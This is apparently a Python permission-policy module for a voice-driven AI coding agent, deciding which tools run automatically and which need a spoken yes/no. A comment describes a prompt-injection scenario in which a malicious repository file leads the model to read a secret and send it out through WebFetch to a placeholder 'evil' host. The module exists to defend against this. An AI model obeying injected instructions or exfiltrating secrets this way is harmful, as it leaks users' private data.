"""Permission policy: which tools auto-approve vs. need a spoken yes/no.

Evaluated inside the Agent SDK's `can_use_tool` callback. Risky tools are NOT
placed in `allowed_tools` — doing so pre-approves them and bypasses the callback
entirely (SDK permission order runs Allow Rules before the callback).
"""
from __future__ import annotations

import os

# Read-only / local / non-destructive tools: auto-approved silently.
#
# NOTE: outbound-network tools (WebFetch, WebSearch) are deliberately NOT here.
# "Read-only to the local filesystem" is not the same as "no outbound side
# effect": WebFetch issues an attacker-controllable outbound request, so a
# prompt-injected model (e.g. from a malicious file in the repo) could read a
# local secret via Read and then exfiltrate it via WebFetch("https://evil/?d=…")
# with no user-visible approval. Classifying them "risky" routes them through
# the normal permission gate — surfaced for a spoken yes/no in default/plan, and
# auto-approved only under explicit `auto` mode — instead of being silently
# allowed in every mode.
SAFE_TOOLS: frozenset[str] = frozenset({
    "Read", "Grep", "Glob", "LS",
    "TodoWrite", "NotebookRead",
    "ToolSearch",  # loads tool schemas — pure metadata, runs nothing
})

# Always surface to the user as a choice (not a yes/no permission).
QUESTION_TOOL = "AskUserQuestion"

# File-editing tools — auto-approved in the "acceptEdits" permission mode.
EDIT_TOOLS: frozenset[str] = frozenset({"Edit", "Write", "MultiEdit", "NotebookEdit"})


def is_edit_tool(tool_name: str) -> bool:
    return tool_name in EDIT_TOOLS


def mode_covers(mode: str, tool_name: str) -> bool:
    """True when a permission mode would auto-approve this tool's permission
    prompt — used to resolve a prompt that's already pending when the user
    switches modes mid-prompt ('switch to auto mode' shouldn't leave the
    prompt hanging). auto approves everything; acceptEdits approves file
    edits only."""
    if mode == "auto":
        return True
    if mode == "acceptEdits":
        return tool_name in EDIT_TOOLS
    return False


_PLANS_DIR = os.path.realpath(os.path.expanduser("~/.claude/plans"))


def is_plan_file_write(tool_name: str, tool_input: dict | None) -> bool:
    """True when an edit tool is writing inside ~/.claude/plans — plan mode's
    own plan file, which the vanilla CLI writes without prompting."""
    if tool_name not in EDIT_TOOLS:
        return False
    fp = str((tool_input or {}).get("file_path")
             or (tool_input or {}).get("notebook_path") or "")
    if not fp:
        return False
    real = os.path.realpath(os.path.expanduser(fp))
    return real.startswith(_PLANS_DIR + os.sep)

# MCP tool prefixes that are auto-approved (treated as safe). Claude-in-Chrome
# browser control is confined to a browser, so navigate/click/fill run without a
# spoken prompt each time (per product decision). Add more prefixes as needed.
SAFE_MCP_PREFIXES: tuple[str, ...] = ("mcp__claude-in-chrome__",)


def classify(tool_name: str) -> str:
    """Return one of: 'safe', 'question', 'risky'."""
    if tool_name == QUESTION_TOOL:
        return "question"
    if tool_name in SAFE_TOOLS:
        return "safe"
    if any(tool_name.startswith(p) for p in SAFE_MCP_PREFIXES):
        return "safe"
    return "risky"
